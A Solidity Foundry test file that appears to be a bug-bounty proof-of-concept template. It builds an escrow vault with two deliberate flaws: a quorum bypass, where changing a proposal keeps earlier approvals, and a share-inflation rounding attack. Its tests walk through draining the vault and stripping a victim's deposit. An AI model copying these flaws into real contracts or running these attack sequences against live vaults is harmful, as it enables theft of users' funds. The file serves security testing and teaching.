// SPDX-License-Identifier: MIT OR Apache-2.0
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

/**
 * @title QuantumFlex Deterministic Bug Bounty PoC Template (QF-BOUNTY-02)
 * @notice Runs 100% locally via: forge test --match-contract PoC_EscrowAndDecimalInvariants -vvv --fuzz-seed 0x318ffd7
 * @dev Zero mainnet state mutation (QF-BOUNTY-01). Demonstrates Archetype A (Quorum/Escrow TOCTOU)
 * and Archetype B (USDC 1e6 vs 1e18 Accounting Precision Drain).
 */
contract VulnerableEscrowVault {
    uint256 public totalShares;
    uint256 public totalAssetsUSDC; // 6-decimal asset (e.g., USDC = 1e6)
    address public signerA;
    address public signerB;

    struct WithdrawalProposal {
        address recipient;
        uint256 usdcAmount;
        uint8 approvals;
        bool executed;
    }

    mapping(uint256 => WithdrawalProposal) public proposals;
    mapping(uint256 => mapping(address => bool)) public hasApproved;

    constructor(address _a, address _b) {
        signerA = _a;
        signerB = _b;
    }

    // ARCHETYPE B BUG: Naive 1e18 share scaling against 1e6 USDC truncates small/rounding remainders
    function depositUSDC(uint256 usdcAmount) external returns (uint256 sharesMinted) {
        require(usdcAmount > 0, "Zero deposit");
        if (totalShares == 0 || totalAssetsUSDC == 0) {
            sharesMinted = usdcAmount * 1e12; // Scales 1e6 -> 1e18
        } else {
            // Integer division truncation allows rounding-direction extraction when totalAssetsUSDC is inflated
            sharesMinted = (usdcAmount * totalShares) / totalAssetsUSDC;
        }
        totalAssetsUSDC += usdcAmount;
        totalShares += sharesMinted;
    }

    // Direct ERC-20 balance donation / sync (e.g., flashloan donation or direct transfer)
    function directAssetDonation(uint256 usdcAmount) external {
        totalAssetsUSDC += usdcAmount;
    }

    // ARCHETYPE A & C BUG: Parameter update (TOCTOU) does not reset prior signer approvals
    function updateProposalRecipient(uint256 proposalId, address newRecipient, uint256 newAmount) external {
        require(msg.sender == signerA || msg.sender == signerB, "Unauthorized");
        WithdrawalProposal storage p = proposals[proposalId];
        require(!p.executed, "Already executed");
        p.recipient = newRecipient;
        p.usdcAmount = newAmount;
        // MISSING INVARIANT: p.approvals = 0; and clearing hasApproved[proposalId]
    }

    function approveProposal(uint256 proposalId) external {
        require(msg.sender == signerA || msg.sender == signerB, "Unauthorized");
        require(!hasApproved[proposalId][msg.sender], "Duplicate approval");
        hasApproved[proposalId][msg.sender] = true;
        proposals[proposalId].approvals += 1;
    }

    function executeProposal(uint256 proposalId) external {
        WithdrawalProposal storage p = proposals[proposalId];
        require(!p.executed, "Already executed");
        require(p.approvals >= 2, "Quorum not met");
        p.executed = true;
        totalAssetsUSDC -= p.usdcAmount;
    }
}

contract PoC_EscrowAndDecimalInvariants is Test {
    VulnerableEscrowVault internal vault;
    address internal alice = address(0xA11CE);
    address internal bob = address(0xB0B);
    address internal attacker = address(0xBEEF);

    function setUp() public {
        vault = new VulnerableEscrowVault(alice, bob);
        // Seed 1,000,000 USDC (6 decimals = 1_000_000 * 1e6)
        vault.depositUSDC(1_000_000 * 1e6);
    }

    /// @notice Proves TOCTOU Quorum Bypass: Signer B swaps recipient & amount after Signer A approves
    function test_PoC_QuorumTOCTOUBypass() public {
        uint256 pid = 1;

        // 1. Alice proposes and approves a legitimate 100 USDC payout to Alice
        vm.startPrank(alice);
        vault.updateProposalRecipient(pid, alice, 100 * 1e6);
        vault.approveProposal(pid);
        vm.stopPrank();

        // 2. Bob (compromised single endpoint) mutates proposal parameters in-flight (TOCTOU)
        // without invalidating Alice's prior approval, then adds the 2nd approval and drains 1,000,000 USDC
        vm.startPrank(bob);
        vault.updateProposalRecipient(pid, attacker, 1_000_000 * 1e6);
        vault.approveProposal(pid);
        vault.executeProposal(pid);
        vm.stopPrank();

        assertEq(vault.totalAssetsUSDC(), 0, "INVARIANT BROKEN: Full 1M USDC treasury drained via TOCTOU quorum bypass");
    }

    /// @notice Proves Archetype B: 6-Decimal USDC inflation attack forces 0-share minting on victim deposit
    function test_PoC_USDC6DecimalRoundingInflationAttack() public {
        VulnerableEscrowVault freshVault = new VulnerableEscrowVault(alice, bob);
        address victim = address(0xCAFE);

        // 1. Attacker initializes vault with 1 wei of USDC
        vm.prank(attacker);
        uint256 attackerShares = freshVault.depositUSDC(1);
        assertEq(attackerShares, 1e12, "Attacker receives 1e12 shares for 1 wei USDC");

        // 2. Attacker inflates totalAssetsUSDC by donating 2,000,000 USDC directly
        // totalAssetsUSDC becomes 2,000,000 * 1e6 + 1 = 2,000,000,000,001
        freshVault.directAssetDonation(2_000_000 * 1e6);
        assertEq(freshVault.totalAssetsUSDC(), 2_000_000 * 1e6 + 1);

        // 3. Victim deposits a small amount (e.g. 1 wei USDC)
        // Expected shares: (1 * 1e12) / 2_000_000_000_001 = 0 (integer division truncation)
        vm.prank(victim);
        uint256 victimShares = freshVault.depositUSDC(1);

        // Invariant broken: Victim deposited non-zero assets but received ZERO shares
        assertEq(victimShares, 0, "INVARIANT BROKEN: Victim received 0 shares for non-zero deposit");
        assertEq(freshVault.totalShares(), attackerShares, "Attacker retains 100% share ownership of victim funds");
    }
}
